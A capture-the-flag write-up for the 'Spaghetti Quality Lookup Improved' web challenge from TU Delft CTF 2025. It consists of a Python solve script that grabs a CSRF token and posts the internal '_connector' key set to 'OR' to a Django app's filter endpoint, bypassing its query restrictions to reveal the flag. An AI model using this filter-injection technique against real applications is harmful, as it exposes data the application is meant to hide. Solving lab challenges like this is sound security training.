# Spaghetti Quality Lookup Improved Writeup

## 题目信息
- 比赛：TU Delft CTF 2025
- 类别：web
- 分值：475
- 作者：ksaweryr

## 解题思路
### solve.py
```python
import httpx
import re

CSRF_PAT = re.compile(r'<input type="hidden" name="csrfmiddlewaretoken" value="([^"]+?)">')
FLAG_PAT = re.compile(r'TUDCTF{***REDACTED***}]+}')

HOST = 'localhost'
PORT = '8000'
BASE_URL = f'http://{HOST}:{PORT}'

with httpx.Client() as session:
    resp = session.get(BASE_URL)
    csrf = CSRF_PAT.findall(resp.text)[0]
    resp = session.post(f'{BASE_URL}/add_filter', data={'csrfmiddlewaretoken': csrf, 'lookup-input': '_connector', 'value-input': 'OR'}, follow_redirects=True)
    csrf = CSRF_PAT.findall(resp.text)[0]
    resp = session.post(f'{BASE_URL}/add_filter', data={'csrfmiddlewaretoken': csrf, 'lookup-input': 'spaghetti', 'value-input': 'Flaghetti'}, follow_redirects=True)
    print(FLAG_PAT.findall(resp.text)[0])

```